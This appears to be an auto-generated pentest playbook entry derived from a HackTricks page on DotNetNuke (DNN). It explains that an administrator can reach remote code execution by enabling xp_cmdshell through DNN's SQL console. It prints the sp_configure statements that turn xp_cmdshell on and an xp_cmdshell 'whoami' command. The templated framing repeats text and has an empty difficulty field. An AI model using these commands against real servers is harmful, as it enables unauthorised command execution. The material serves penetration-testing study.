# DotNetNuke (DNN)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-01B5BC745E572A70`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/dotnetnuke-dnn.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/dotnetnuke-dnn.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

If you enter as administrator in DNN it's easy to obtain RCE.

## Concept

If you enter as administrator in DNN it's easy to obtain RCE.

## Objective

Reproduce the documented solution for DotNetNuke (DNN) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Via SQL
- Via SQL (command 2)

## Tools

file

## Phases

### analysis: Via SQL

A SQL console is accessible under the Settings page where you can enable xp_cmdshell and run operating system commands. Use these lines to enable xp_cmdshell: And press "Run Script" to run that sQL sentences. Then, use something like the following to run OS commands:

Documented artifact:
EXEC sp_configure 'show advanced options', '1'
RECONFIGURE
EXEC sp_configure 'xp_cmdshell', '1' 
RECONFIGURE

### analysis: Via SQL (command 2)

A SQL console is accessible under the Settings page where you can enable xp_cmdshell and run operating system commands. Use these lines to enable xp_cmdshell: And press "Run Script" to run that sQL sentences. Then, use something like the following to run OS commands:

Documented artifact:
xp_cmdshell 'whoami'

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/dotnetnuke-dnn.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/dotnetnuke-dnn.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
